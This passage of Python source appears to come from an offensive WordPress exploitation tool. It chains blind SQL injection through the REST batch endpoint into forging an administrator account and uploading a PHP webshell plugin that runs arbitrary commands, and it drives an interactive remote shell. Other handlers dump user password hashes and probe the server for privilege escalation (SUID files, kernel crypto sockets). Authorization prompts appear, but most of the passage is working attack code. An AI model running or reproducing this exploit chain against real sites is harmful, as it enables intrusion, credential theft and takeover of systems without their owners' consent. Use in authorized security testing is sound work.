            {"_wpnonce": nonce, "_wp_http_referer": "/wp-admin/plugin-install.php?tab=upload",
             "install-plugin-submit": "Install Now"},
            {"pluginzip": (f"{self._slug}.zip", self._zip())})
        self._post("/wp-admin/update.php?action=upload-plugin", body, {"Content-Type": ctype})
        return f"/wp-content/plugins/{self._slug}/{self._slug}.php"

    def run(self, path: str, command: str) -> Optional[str]:
        out = self._get(f"{path}?" + urllib.parse.urlencode({"t": self._token, "c": command}))
        m = re.search(rf"{_SH}::(.*?)::END", out, re.S)
        return m.group(1) if m else None

    def _get(self, p):
        return self._opener.open(self.base + p, timeout=self.timeout).read().decode("utf-8", "replace")

    def _post(self, p, d, h=None):
        d = urllib.parse.urlencode(d).encode() if isinstance(d, dict) else d
        return self._opener.open(urllib.request.Request(self.base + p, data=d, headers=h or {}),
                                 timeout=self.timeout).read().decode("utf-8", "replace")

    def _zip(self) -> bytes:
        php = (
            "<?php\n"
            f"/*\nPlugin Name: {self._slug}\nDescription: Wpscc webshell. DELETE AFTER TESTING.\n*/\n"
            "chdir(__DIR__);\n"
            f"if (hash_equals('{self._token}',(string)($_GET['t']??'')) && isset($_GET['c'])) {{\n"
            f"    echo '{_SH}::' . shell_exec((string)$_GET['c']) . '::END';\n}}\n")
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
            z.writestr(f"{self._slug}/{self._slug}.php", php)
        return buf.getvalue()

    @staticmethod
    def _nonce(html: str) -> Optional[str]:
        m = (re.search(r'action="[^"]*action=upload-plugin".*?name="_wpnonce"[^>]*value="([0-9a-f]+)"', html, re.S)
             or re.search(r'name="_wpnonce"[^>]*value="([0-9a-f]+)"', html))
        return m.group(1) if m else None

    @staticmethod
    def _multipart(fields: Dict[str, str], files: Dict[str, Tuple[str, bytes]]) -> Tuple[bytes, str]:
        b = "----Wpscc" + uuid.uuid4().hex
        buf = io.BytesIO()
        for k, v in fields.items():
            buf.write(f"--{b}\r\nContent-Disposition: form-data; name=\"{k}\"\r\n\r\n{v}\r\n".encode())
        for k, (fn, data) in files.items():
            buf.write(f"--{b}\r\nContent-Disposition: form-data; name=\"{k}\"; filename=\"{fn}\"\r\n".encode())
            buf.write(b"Content-Type: application/octet-stream\r\n\r\n" + data + b"\r\n")
        buf.write(f"--{b}--\r\n".encode())
        return buf.getvalue(), f"multipart/form-data; boundary={b}"


# ══════════════════════════════════════════════════════════════════════════════
# pre-auth RCE: PreAuthRCE
# ══════════════════════════════════════════════════════════════════════════════

class PreAuthRCE:
    UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
          "(KHTML, like Gecko) Chrome/126.0 Safari/537.36")
    PRIMER = "http://:"
    EMBED_ATTR = 'a:2:{s:5:"width";s:3:"500";s:6:"height";s:3:"750";}'

    def __init__(self, base, timeout=30, proxy=None, sleep=4.0, route="auto"):
        self.base = base.rstrip("/")
        self.timeout = timeout
        self.sleep = float(sleep)
        self.route = route
        self._proxy = proxy
        self.batch = None
        self._base = 0.0
        self._normalized = False
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        handlers = [urllib.request.HTTPSHandler(context=ctx), _KeepPost()]
        if proxy:
            handlers.append(urllib.request.ProxyHandler({"http": proxy, "https": proxy}))
        else:
            handlers.append(urllib.request.ProxyHandler({}))
        self.opener = urllib.request.build_opener(*handlers)

    def _normalize_base(self):
        if self._normalized:
            return
        self._normalized = True
        try:
            req = urllib.request.Request(self.base + "/", headers={"User-Agent": self.UA})
            with self.opener.open(req, timeout=self.timeout) as r:
                u = urllib.parse.urlparse(r.geturl())
                if u.scheme and u.netloc:
                    canon = "%s://%s" % (u.scheme, u.netloc)
                    if canon != self.base:
                        self.base = canon
                        self.batch = None
        except Exception:
            pass

    def _raw(self, url, data=None, headers=None, method=None):
        hdrs = dict(headers or {})
        hdrs.setdefault("User-Agent", self.UA)
        req = urllib.request.Request(url, data=data, headers=hdrs, method=method)
        t0 = time.perf_counter()
        try:
            with self.opener.open(req, timeout=self.timeout) as r:
                return r.status, time.perf_counter() - t0, r.read(), r.geturl()
        except urllib.error.HTTPError as e:
            return e.code, time.perf_counter() - t0, e.read(), getattr(e, "url", url)

    def _endpoints(self):
        if self.route == "wp-json":
            return [self.base + "/wp-json/batch/v1"]
        if self.route == "rest-route":
            return [self.base + "/?rest_route=/batch/v1"]
        return [self.base + "/?rest_route=/batch/v1", self.base + "/wp-json/batch/v1"]

    @staticmethod
    def _envelope(author_exclude):
        enc = urllib.parse.quote(author_exclude, safe="")
        inner = {"requests": [
            {"method": "POST", "path": "///"},
            {"method": "GET",  "path": "/wp/v2/users?author_exclude=" + enc},
            {"method": "GET",  "path": "/wp/v2/posts"},
        ]}
        return {"requests": [
            {"method": "POST", "path": "/v2/categories", "body": {"name": "x"}},
            {"method": "POST", "path": "///", "body": {"name": "x"}},
            {"method": "POST", "path": "/wp/v2/posts", "body": inner},
            {"method": "POST", "path": "/batch/v1", "body": {"requests": []}},
        ]}

    def probe(self, author_exclude):
        self._normalize_base()
        body = json.dumps(self._envelope(author_exclude)).encode()
        headers = {"Content-Type": "application/json"}
        if self.batch is None:
            for ep in self._endpoints():
                st, _, _, final = self._raw(ep, data=body, headers=headers, method="POST")
                if st in (200, 207):
                    self.batch = final
                    break
            if self.batch is None:
                self.batch = self._endpoints()[0]
        st, el, _, _ = self._raw(self.batch, data=body, headers=headers, method="POST")
        return st, el

    @staticmethod
    def _sleep_payload(seconds):
        return "0) OR (SELECT 1 FROM (SELECT SLEEP(%g))x)-- -" % seconds

    def detect(self, rounds=3):
        fast = statistics.median(self.probe(self._sleep_payload(0))[1] for _ in range(rounds))
        slow = statistics.median(self.probe(self._sleep_payload(self.sleep))[1] for _ in range(rounds))
        self._base = fast
        delta = slow - fast
        vulnerable = delta >= (self.sleep * 0.6) and fast < (self.sleep * 0.5)
        return {"fast": fast, "slow": slow, "delta": delta, "vulnerable": vulnerable}

    def _oracle(self, cond, unit=0.6):
        payload = "0) OR (SELECT 1 FROM (SELECT IF((%s),SLEEP(%g),0))x)-- -" % (cond, unit)
        _, el = self.probe(payload)
        return el > (self._base + unit * 0.6)

    def read_scalar(self, expr, maxlen=40, unit=0.6):
        v = "COALESCE((%s),'')" % expr
        lo, hi = 0, maxlen
        while lo < hi:
            mid = (lo + hi + 1) // 2
            if self._oracle("CHAR_LENGTH(%s)>=%d" % (v, mid), unit):
                lo = mid
            else:
                hi = mid - 1
        out = ""
        for pos in range(1, lo + 1):
            a, b = 32, 126
            while a < b:
                mid = (a + b + 1) // 2
                if self._oracle("ASCII(SUBSTRING(%s,%d,1))>=%d" % (v, pos, mid), unit):
                    a = mid
                else:
                    b = mid - 1
            out += chr(a)
        return out

    def read_int(self, query, unit=0.6):
        expr = "COALESCE((%s),0)" % query
        lo, hi = 0, 1
        while self._oracle("%s >= %d" % (expr, hi), unit):
            lo, hi = hi, hi * 2
        while lo < hi:
            mid = (lo + hi + 1) // 2
            if self._oracle("%s >= %d" % (expr, mid), unit):
                lo = mid
            else:
                hi = mid - 1
        return lo

    def _rce_send(self, inner_requests, timeout=None):
        payload = {"requests": [
            {"method": "POST", "path": self.PRIMER},
            {"method": "POST", "path": "/wp/v2/posts",
             "body": {"requests": inner_requests}},
            {"method": "POST", "path": "/batch/v1"},
        ]}
        ep = self.batch or self._endpoints()[0]
        body = json.dumps(payload).encode()
        hdrs = {"Content-Type": "application/json", "User-Agent": self.UA}
        req = urllib.request.Request(ep, data=body, headers=hdrs, method="POST")
        try:
            with self.opener.open(req, timeout=timeout or self.timeout) as resp:
                return resp.read()
        except urllib.error.HTTPError as e:
            return e.read()

    @staticmethod
    def _hex(value):
        return "0x%s" % value.encode().hex() if value else "''"

    def _post_row(self, post_id, content, title, status, name, parent, post_type):
        h = self._hex
        return ",".join((
            str(post_id), "1",
            h("2020-01-01 00:00:00"), h("2020-01-01 00:00:00"),
            h(content), h(title), "''",
            h(status), h("closed"), h("closed"), "''",
            h(name), "''", "''",
            h("2020-01-01 00:00:00"), h("2020-01-01 00:00:00"), "''",
            str(parent), "''", "0",
            h(post_type), "''", "0",
        ))

    def _forge(self, rows, extra_requests=()):
        query = ("1) AND 1=0 UNION ALL SELECT "
                 + " UNION ALL SELECT ".join(rows) + " -- -")
        self._rce_send([
            {"method": "GET", "path": self.PRIMER},
            {"method": "GET", "path": "/wp/v2/widgets?"
             + urllib.parse.urlencode({"author_exclude": query, "per_page": -1,
                                       "orderby": "none", "context": "view"})},
            {"method": "GET", "path": "/wp/v2/posts"},
            *extra_requests,
        ], timeout=60)

    def deploy(self):
        self._normalize_base()
        try:
            with self.opener.open(
                urllib.request.Request(
                    self.base + "/?rest_route=/wp/v2/posts&per_page=1&_fields=link",
                    headers={"User-Agent": self.UA}), timeout=15) as resp:
                items = json.loads(resp.read())
        except Exception:
            items = []
        if not items or not items[0].get("link"):
            raise RuntimeError("no published post for oEmbed anchor")

        link = urllib.parse.urlsplit(items[0]["link"])
        token = secrets.token_hex(6)
        embed_urls = [
            urllib.parse.urlunsplit((
                link.scheme, link.netloc, link.path, link.query,
                "%s%d" % (token, i)))
            for i in range(3)]

        sys.stderr.write("[2/6] seeding oEmbed caches ...\n")
        seed_content = "".join(
            '[embed width="500" height="750"]%s[/embed]' % u for u in embed_urls)
        self._forge([self._post_row(
            0, seed_content, "seed", "publish", "seed", 0, "post")])

        sys.stderr.write("[3/6] recon: reading DB table prefix via blind SQLi ...\n")
        posts_table = self.read_scalar(
            "SELECT TABLE_NAME FROM INFORMATION_SCHEMA.TABLES "
            "WHERE TABLE_SCHEMA=DATABASE() "
            "AND RIGHT(TABLE_NAME,6)=0x5f706f737473 "
            "ORDER BY CHAR_LENGTH(TABLE_NAME),TABLE_NAME LIMIT 1", 64)
        if not re.fullmatch(r"[A-Za-z0-9_$]+", posts_table):
            raise RuntimeError("could not resolve posts table (%r)" % posts_table)
        prefix = posts_table[:-5]
        sys.stderr.write("[+] table prefix: %s\n" % (prefix or "(empty)"))

        sys.stderr.write("[3/6] recon: locating an administrator account ...\n")
        admin_id = self.read_int(
            "SELECT u.ID FROM `%susers` u JOIN `%susermeta` m "
            "ON m.user_id=u.ID WHERE m.meta_key=%s "
            "AND INSTR(m.meta_value,%s)>0 "
            "ORDER BY u.ID LIMIT 1" % (
                prefix, prefix,
                self._hex(prefix + "capabilities"),
                self._hex('s:13:"administrator";b:1;')))
        if admin_id < 1:
            raise RuntimeError("could not locate an administrator")
        sys.stderr.write("[+] admin ID: %d\n" % admin_id)

        sys.stderr.write("[3/6] recon: recovering seeded oEmbed cache post IDs ...\n")
        cache_ids = []
        for u in embed_urls:
            key = hashlib.md5((u + self.EMBED_ATTR).encode()).hexdigest()
            pid = self.read_int(
                "SELECT ID FROM `%s` WHERE post_type=0x6f656d6265645f6361636865 "
                "AND post_name=0x%s ORDER BY ID DESC LIMIT 1" % (
                    posts_table, key.encode().hex()))
            if pid < 1:
                raise RuntimeError("oEmbed cache seeding failed")
            cache_ids.append(pid)
        if len(set(cache_ids)) != 3:
            raise RuntimeError("oEmbed cache IDs not distinct")
        sys.stderr.write("[+] cache IDs: %s\n" % cache_ids)

        username = "bwp_%s" % token
        password = "Bwp!%s" % secrets.token_urlsafe(15)
        email = "%s@Wpscc.local" % username
        outer = 1800000000 + secrets.randbelow(100000000)
        nav_id, inner_id = outer + 1, outer + 2

        changeset = json.dumps({
            "nav_menu_item[%d]" % nav_id: {
                "value": {
                    "object_id": 0, "object": "", "menu_item_parent": 0,
                    "position": 0, "type": "custom", "title": "proof",
                    "url": "https://example.invalid/",
                    "target": "", "attr_title": "", "description": "proof",
                    "classes": "", "xfn": "", "status": "publish",
                    "nav_menu_term_id": 0, "_invalid": False,
                },
                "type": "nav_menu_item", "user_id": admin_id,
            }
        }, separators=(",", ":"))

        poisoned = (
            self._post_row(0,
                '[embed width="500" height="750"]%s[/embed]' % embed_urls[1],
                "trigger", "publish", "trigger", 0, "post"),
            self._post_row(cache_ids[0], changeset, "changeset", "future",
                str(uuid.uuid4()), outer, "customize_changeset"),
            self._post_row(outer, "outer", "outer", "draft",
                "outer", cache_ids[0], "post"),
            self._post_row(cache_ids[1], "", "cache", "publish",
                "cache", cache_ids[0], "post"),
            self._post_row(nav_id, "nav", "nav", "publish",
                "nav", cache_ids[2], "nav_menu_item"),
            self._post_row(cache_ids[2], "parse", "parse", "parse",
                "parse", inner_id, "request"),
            self._post_row(inner_id, "inner", "inner", "draft",
                "inner", cache_ids[2], "post"),
        )
        new_admin = {"username": username, "email": email,
                     "password": password, "roles": ["administrator"]}

        sys.stderr.write("[4/6] forging changeset + creating administrator ...\n")
        self._forge(poisoned, extra_requests=[
            {"method": "POST", "path": "/wp/v2/users", "body": new_admin},
            {"method": "POST", "path": "/wp/v2/users", "body": new_admin},
        ])

        sys.stderr.write("[+] administrator created: %s\n" % email)
        sys.stderr.write("[5/6] logging in and deploying self-cleaning webshell ...\n")

        ssl_ctx = ssl.create_default_context()
        ssl_ctx.check_hostname = False
        ssl_ctx.verify_mode = ssl.CERT_NONE
        sh = [urllib.request.HTTPSHandler(context=ssl_ctx),
              urllib.request.HTTPCookieProcessor(cookiejar.CookieJar()), _KeepPost()]
        if self._proxy:
            sh.append(urllib.request.ProxyHandler(
                {"http": self._proxy, "https": self._proxy}))
        else:
            sh.append(urllib.request.ProxyHandler({}))
        session = urllib.request.build_opener(*sh)

        session.open(urllib.request.Request(
            self.base + "/wp-login.php",
            headers={"User-Agent": self.UA}), timeout=15).read()
        session.open(urllib.request.Request(
            self.base + "/wp-login.php",
            data=urllib.parse.urlencode({
                "log": username, "pwd": password, "wp-submit": "Log In",
                "redirect_to": self.base + "/wp-admin/",
                "testcookie": "1"}).encode(),
            headers={"User-Agent": self.UA},
            method="POST"), timeout=30).read()

        with session.open(urllib.request.Request(
                self.base + "/wp-admin/users.php",
                headers={"User-Agent": self.UA}), timeout=30) as resp:
            users_page = resp.read().decode(errors="replace")
        if username not in users_page:
            raise RuntimeError("admin login failed (user not created?)")

        slug = "Wpscc-%s" % secrets.token_hex(6)
        route = secrets.token_hex(12)
        marker = secrets.token_hex(12)
        php = (
            "<?php\n"
            "/* Plugin Name: %s */\n"
            "add_action('rest_api_init', function () {\n"
            "    register_rest_route('Wpscc/v1', '/%s', array(\n"
            "        'methods' => 'POST', 'permission_callback' => '__return_true',\n"
            "        'callback' => function ($r) {\n"
            "            if ($r->get_param('rm')) {\n"
            "                require_once ABSPATH.'wp-admin/includes/plugin.php';\n"
            "                deactivate_plugins(plugin_basename(__FILE__), true);\n"
            "                @unlink(__FILE__);\n"
            "                return new WP_REST_Response(array(\n"
            "                    'marker' => '%s', 'output' => 'Wpscc_REMOVED'));\n"
            "            }\n"
            "            ob_start(); passthru(base64_decode($r->get_param('c')).' 2>&1');\n"
            "            $o = ob_get_clean();\n"
            "            return new WP_REST_Response(array(\n"
            "                'marker' => '%s', 'output' => $o));\n"
            "        },\n"
            "    ));\n"
            "});\n" % (slug, route, marker, marker)).encode()

        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
            z.writestr("%s/%s.php" % (slug, slug), php)

        with session.open(urllib.request.Request(
                self.base + "/wp-admin/plugin-install.php?tab=upload",
                headers={"User-Agent": self.UA}), timeout=30) as resp:
            page = resp.read().decode(errors="replace")
        nonce = re.search(r'name="_wpnonce" value="([^"]+)"', page)
        if not nonce:
            raise RuntimeError("plugin-upload nonce not found")

        boundary = "----Wpscc%s" % secrets.token_hex(12)
        body = b"".join((
            ("--%s\r\nContent-Disposition: form-data; "
             "name=\"_wpnonce\"\r\n\r\n%s\r\n" % (boundary, nonce.group(1))).encode(),
            ("--%s\r\nContent-Disposition: form-data; "
             "name=\"_wp_http_referer\"\r\n\r\n"
             "/wp-admin/plugin-install.php?tab=upload\r\n" % boundary).encode(),
            ("--%s\r\nContent-Disposition: form-data; "
             "name=\"pluginzip\"; filename=\"%s.zip\"\r\n"
             "Content-Type: application/zip\r\n\r\n" % (boundary, slug)).encode(),
            buf.getvalue(),
            ("\r\n--%s--\r\n" % boundary).encode(),
        ))
        with session.open(urllib.request.Request(
                self.base + "/wp-admin/update.php?action=upload-plugin",
                data=body,
                headers={"Content-Type": "multipart/form-data; boundary=%s" % boundary,
                         "User-Agent": self.UA},
                method="POST"), timeout=60) as resp:
            install_page = resp.read().decode(errors="replace")

        activate = re.search(
            r'href="([^"]*plugins\.php\?action=activate[^"]*)"', install_page)
        if not activate:
            raise RuntimeError("plugin install/activation link not found")
        session.open(urllib.request.Request(
            urllib.parse.urljoin(self.base + "/wp-admin/",
                                html_mod.unescape(activate.group(1))),
            headers={"User-Agent": self.UA}), timeout=30).read()

        shell_url = self.base + "/?rest_route=/Wpscc/v1/%s" % route

        def _call(params):
            req = urllib.request.Request(
                shell_url, data=json.dumps(params).encode(),
                headers={"Content-Type": "application/json", "User-Agent": self.UA},
                method="POST")
            with self.opener.open(req, timeout=60) as resp:
                result = json.loads(resp.read())
            if result.get("marker") != marker:
                raise RuntimeError("webshell did not respond correctly")
            return result["output"]

        def run(command):
            return _call({"c": base64.b64encode(command.encode()).decode()})

        def cleanup():
            try:
                _call({"rm": "1"})
            except Exception:
                pass

        return username, password, run, cleanup

    def exploit(self, command):
        username, password, run, cleanup = self.deploy()
        try:
            output = run(command)
        finally:
            cleanup()
        return username, password, output


# ══════════════════════════════════════════════════════════════════════════════
# interactive shell
# ══════════════════════════════════════════════════════════════════════════════

def _interactive_shell(run_func, host, prompt_prefix="Wpscc"):
    print("[+] interactive command loop on %s (type 'exit' or Ctrl-D to quit)" % host)
    print("[*] note: web command loop, not a PTY; job control and TTY-only tools "
          "will not work")
    cwd = "/var/www/html"
    try:
        out = run_func("pwd")
        if out.strip():
            cwd = out.strip().splitlines()[-1]
    except Exception:
        pass
    while True:
        try:
            line = input("%s:%s$ " % (prompt_prefix, cwd)).strip()
        except (EOFError, KeyboardInterrupt):
            print()
            break
        if not line:
            continue
        if line in ("exit", "quit"):
            break
        if line == "pwd":
            print(cwd)
            continue
        if line.startswith("cd"):
            try:
                parts = shlex.split(line)
            except ValueError as e:
                print("cd: %s" % e)
                continue
            target = parts[1] if len(parts) > 1 else "~"
            cmd = "cd %s && cd %s && pwd" % (shlex.quote(cwd), shlex.quote(target))
            try:
                out = run_func(cmd)
            except (RuntimeError, urllib.error.URLError) as e:
                print("cd: %s" % e)
                continue
            if out.strip():
                cwd = out.strip().splitlines()[-1]
            continue
        try:
            out = run_func("cd %s && %s" % (shlex.quote(cwd), line))
        except (RuntimeError, urllib.error.URLError) as e:
            print("[-] %s" % e)
            continue
        if out:
            print(out, end="" if out.endswith("\n") else "\n")


def _repl_postauth(sess: AdminSession, path: str) -> None:
    """Interactive shell using AdminSession.run()."""
    pwd = sess.run(path, "pwd")
    if pwd is None:
        bad("webshell not responding")
        return
    cwd = pwd.strip() or "/"
    info("interactive shell -- 'exit' or Ctrl-D to quit")
    while True:
        try:
            line = input(_c("36", "%s $ " % cwd))
        except (EOFError, KeyboardInterrupt):
            print()
            return
        cmd = line.strip()
        if not cmd:
            continue
        if cmd in ("exit", "quit"):
            return
        out = sess.run(path, f"cd {shlex.quote(cwd)} 2>/dev/null; {cmd}; printf '{_CWD}%s' \"$(pwd)\"")
        if out is None:
            bad("no response")
            continue
        bodytext, mark, tail = out.rpartition(_CWD)
        if mark:
            cwd = tail.strip() or cwd
            out = bodytext
        out = out.rstrip("\n")
        if out:
            print(out)


# ══════════════════════════════════════════════════════════════════════════════
# command handlers
# ══════════════════════════════════════════════════════════════════════════════

def cmd_check(args):
    url = args.url
    if "://" not in url:
        url = "http://" + url

    # try content-based first
    hdrs = _parse_headers(getattr(args, "header", None))
    c = Client(url, timeout=args.timeout, proxy=getattr(args, "proxy", None),
               headers=hdrs)
    info("checking batch route-confusion markers ...")
    if c.confusion():
        good("batch route-confusion markers present")
    else:
        warn("route-confusion markers not detected")

    info("confirming blind SQLi (content-based oracle) ...")
    if ContentBlindSQLi(c).confirm():
        good("SQL injection confirmed (content-based oracle)")
        return 0

    # fallback to time-based
    info("confirming blind SQLi (time-based differential) ...")
    s = TimeBlindSQLi(url, prefix=getattr(args, "prefix", "wp_"),
                      delay=getattr(args, "delay", DEFAULT_DELAY),
                      timeout=args.timeout,
                      repeats=getattr(args, "repeats", 1))
    fast, slow = s.calibrate()
    margin = slow - fast
    info("baseline fast(1=0)=%.3fs  slow(1=1)=%.3fs  margin=%.3fs" % (fast, slow, margin))
    if margin < max(0.08, s.delay * 0.5):
        bad("NOT vulnerable (no measurable time differential)")
        return 1
    good("VULNERABLE -- blind time-based SQLi confirmed")
    return 0


def cmd_read(args):
    url = args.url
    if "://" not in url:
        url = "http://" + url

    # time-based read (supports all presets)
    s = TimeBlindSQLi(url, prefix=getattr(args, "prefix", "wp_"),
                      delay=getattr(args, "delay", DEFAULT_DELAY),
                      timeout=args.timeout,
                      repeats=getattr(args, "repeats", 1))
    if args.expr:
        expr = args.expr
    else:
        try:
            expr = s.preset(args.preset)
        except KeyError:
            bad("unknown preset: %s" % args.preset)
            return 2
    info("calibrating blind-SQLi timing oracle ...")
    s.calibrate()
    info("extracting via blind SQLi: %s" % expr)
    result = s.extract(expr, cap=getattr(args, "max_len", 128),
                       on_char=lambda cur: print("    " + cur, end="\r", flush=True))
    print(" " * 60, end="\r")
    good(result)
    return 0


def cmd_dump(args):
    """Dump data via blind SQLi — auto-selects content-based or time-based oracle."""
    url = args.url
    if "://" not in url:
        url = "http://" + url

    # try content-based first
    c = Client(url, timeout=args.timeout,
               headers=_parse_headers(getattr(args, "header", None)))
    cb = ContentBlindSQLi(c)
    if cb.confirm():
        good("content-based oracle available")
        s = cb
        _use_time = False
    else:
        warn("content-based oracle unavailable — falling back to time-based")
        s = TimeBlindSQLi(url, prefix=getattr(args, "prefix", "wp_"),
                          delay=getattr(args, "delay", DEFAULT_DELAY),
                          timeout=args.timeout,
                          repeats=getattr(args, "repeats", 1))
        s.calibrate()
        _use_time = True

    def _extract(expr):
        if _use_time:
            return s.extract(expr, cap=getattr(args, "max_len", 128),
                             on_char=(lambda v: print("    " + v, end="\r", flush=True)) if _TTY else None)
        return s.extract(expr, on_char=(lambda v: _prog(v)) if _TTY else None)

    def _integer(expr):
        if _use_time:
            t = _extract(expr).strip()
            if not t.lstrip("-").isdigit():
                raise ValueError("expected int, got %r" % t)
            return int(t)
        return s.integer(expr)

    if args.query:
        info("reading: %s" % args.query)
        result = _extract(args.query)
        print("   ", result)
        _clear()
        return 0

    for label, expr in [("MySQL version", "@@version"),
                        ("DB user", "CURRENT_USER()"),
                        ("DB name", "DATABASE()")]:
        good("%s: %s" % (label, _extract(expr)))

    prefix = getattr(args, "prefix", "wp_")
    try:
        n = _integer("SELECT COUNT(*) FROM %susers" % prefix)
    except ValueError:
        # table prefix might differ — try common ones
        for pfx in ("wp_", "wordpress_", "wp2_", "wpscc_"):
            try:
                n = _integer("SELECT COUNT(*) FROM %susers" % pfx)
                prefix = pfx
                break
            except ValueError:
                continue
        else:
            bad("could not determine user table prefix")
            return 1

    info("%d user(s) in %susers" % (n, prefix))
    for off in range(n):
        good(_extract("SELECT CONCAT_WS(0x7c,ID,user_login,user_pass) FROM %susers ORDER BY ID LIMIT %d,1" % (prefix, off)))
    info("done")
    return 0


def cmd_sqli(args):
    """Direct-author__not_in blind SQLi via DirectClient + DirectBlindSQLi."""
    endpoint = args.endpoint or "/"
    param = args.param or "author_not_in"
    true_contains = getattr(args, "true_contains", None)
    prefix = getattr(args, "prefix", "wp_")

    dc = DirectClient(args.url, endpoint, param, timeout=args.timeout,
                      headers=_parse_headers(getattr(args, "header", None)),
                      true_contains=true_contains)
    time_mode = true_contains is None
    sqli = DirectBlindSQLi(dc, sleep=getattr(args, "delay", DEFAULT_DELAY),
                           repeats=getattr(args, "repeats", 1))
    info("sink: %s%s  param=%s  mode=%s" % (
        args.url.rstrip("/"), endpoint, param,
        "time-based" if time_mode else "boolean"))
    if not sqli.confirm():
        bad("no injection — sink did not react (wrong endpoint/param, or not vulnerable)")
        return 2
    good("author__not_in SQL injection CONFIRMED (CVE-2026-60137).")

    # extract version, db user, siteurl, then user credentials
    v = sqli.extract("@@version")
    good("version: %s" % v)
    u = sqli.extract("CURRENT_USER()")
    good("db_user: %s" % u)
    d = sqli.extract("DATABASE()")
    good("database: %s" % d)
    try:
        siteurl = sqli.extract(
            "SELECT option_value FROM %soptions "
            "WHERE option_name=0x7369746575726c LIMIT 1" % prefix)
        good("siteurl: %s" % siteurl)
    except Exception:
        pass

    # extract user:password hashes
    n = sqli.extract("SELECT COUNT(*) FROM %susers" % prefix)
    try:
        n = int(n.strip())
    except Exception:
        n = 0
    if n:
        info("%d user(s) found" % n)
        for off in range(min(n, 10)):
            row = sqli.extract(
                "SELECT CONCAT_WS(0x7c,user_login,user_pass) "
                "FROM %susers ORDER BY ID LIMIT %d,1" % (prefix, off))
            good("credential: %s" % row)
    else:
        warn("could not enumerate users")

    info("%d requests" % sqli.requests)
    return 0


def cmd_shell(args):
    if not args.cmd and not args.interactive:
        bad("specify --cmd or --interactive")
        return 2
    url = args.url
    if "://" not in url:
        url = "http://" + url
    if not _is_local(url) and not getattr(args, "authorized", False) and not getattr(args, "yes", False):
        if not _confirm_authorization(url, "log in, upload a webshell plugin, and run commands"):
            bad("aborted: authorization not confirmed")
            return 2

    c = Client(url, timeout=args.timeout,
               headers=_parse_headers(getattr(args, "header", None)))
    created = None
    if args.user and args.password:
        user, pw = args.user, args.password
        info("using supplied credentials for %r" % user)
    else:
        info("creating a fresh administrator pre-auth (no hash, no crack) ...")
        try:
            created = AdminCreator(c).create()
        except Exception as e:
            bad("pre-auth admin creation failed: %s" % e)
            warn("fall back with --user/--password (a cracked existing admin from `dump`).")
            return 1
        user, pw = created.username, created.password
        good("administrator created: %s / %s  (borrowed admin id %d)" % (user, pw, created.source_admin_id))
    warn("this uploads a webshell plugin to the target.")
    sess = AdminSession(url)
    info("authenticating as %r ..." % user)
    if not sess.login(user, pw):
        bad("login failed")
        return 1
    good("authenticated")
    info("deploying webshell plugin ...")
    path = sess.deploy()
    good("webshell: %s%s" % (url.rstrip("/"), path))
    rc = 0
    if args.cmd:
        out = sess.run(path, args.cmd)
        if out is None:
            bad("no output (upload failed?)")
            rc = 1
        else:
            print()
            print(out.rstrip("\n"))
            print()
    if args.interactive:
        _repl_postauth(sess, path)
    warn("cleanup: delete %s" % path)
    if created:
        warn("cleanup: remove administrator %r" % created.username)
    return rc


def cmd_rce(args):
    url = args.url
    if "://" not in url:
        url = "http://" + url
    if not _is_local(url) and not args.authorized:
        bad("refusing remote target without --authorized.\n"
            "    Only test assets you own or are explicitly authorized to test.")
        return 2
    t = PreAuthRCE(url, timeout=max(args.timeout, 30), proxy=getattr(args, "proxy", None),
                   sleep=args.sleep, route=args.route)
    info("target: %s" % url)
    info("[1/6] confirming blind SQLi (time-based differential) ...")
    try:
        det = t.detect(rounds=args.rounds)
    except urllib.error.URLError as e:
        bad("%s" % e.reason)
        return 2
    if not det["vulnerable"]:
        bad("not vulnerable (no time differential: fast=%.3fs slow=%.3fs)"
            % (det["fast"], det["slow"]))
        return 1
    good("SQLi confirmed (fast=%.3fs slow=%.3fs)" % (det["fast"], det["slow"]))

    if not args.yes and not _confirm_authorization(
            url, "forge an admin and run the pre-auth RCE chain"):
        bad("aborted: authorization not confirmed")
        return 2

    try:
        user, pw, run_func, cleanup = t.deploy()
    except (RuntimeError, urllib.error.URLError) as e:
        bad("exploit failed: %s" % e)
        return 2
    good("forged administrator: %s : %s" % (user, pw))

    host = urllib.parse.urlparse(url).hostname or ""
    rc = 0
    try:
        if args.interactive:
            _interactive_shell(run_func, host)
        else:
            info("[6/6] executing command: %s" % args.cmd)
            output = run_func(args.cmd)
            good("command output:\n")
            print(output, end="" if output.endswith("\n") else "\n")
    except (RuntimeError, urllib.error.URLError) as e:
        bad("command failed: %s" % e)
        rc = 2
    finally:
        if getattr(args, "no_cleanup", False):
            warn("--no-cleanup: webshell left in place on target")
        else:
            cleanup()
            info("cleanup: removed dropped webshell plugin")
    return rc


def cmd_root_prereq(args):
    url = args.url
    if "://" not in url:
        url = "http://" + url
    if not args.yes and not _confirm_authorization(
            url, "log in, upload a diagnostic plugin, and run commands"):
        bad("aborted: authorization not confirmed")
        return 2

    py_probe = (
        "python3 -c \"import socket; "
        "s=socket.socket(socket.AF_ALG,socket.SOCK_SEQPACKET,0); "
        "s.bind(('aead','authencesn(hmac(sha256),cbc(aes))',0,0)); "
        "print('AF_ALG_AUTHENCESN_OK')\" 2>&1"
    )
    commands = [
        ("uid", "id; id -u"),
        ("uname", "uname -srm"),
        ("arch", "uname -m"),
        ("python", "python3 --version 2>&1 || python --version 2>&1 || true"),
        ("af_alg", py_probe),
        ("crypto", "grep -E '^name[[:space:]]*:[[:space:]]*(authencesn|hmac\\(sha256\\)|cbc\\(aes\\)|aes)' /proc/crypto 2>/dev/null | head -20 || true"),
        ("suid_scan", "find /usr /bin /sbin /opt /snap -xdev -perm -4000 -user root -type f 2>/dev/null | head -50"),
        ("container", "cat /proc/1/cgroup 2>/dev/null | head -20; test -f /.dockerenv && echo DOCKERENV_PRESENT || true"),
    ]

    # use the shell mode's plugin upload to run diagnostic commands
    c = Client(url, timeout=args.timeout,
               headers=_parse_headers(getattr(args, "header", None)))
    created = None
    if args.user and args.password:
        user, pw = args.user, args.password
    else:
        info("creating a fresh administrator pre-auth ...")
        try:
            created = AdminCreator(c).create()
        except Exception as e:
            bad("pre-auth admin creation failed: %s" % e)
            return 1
        user, pw = created.username, created.password
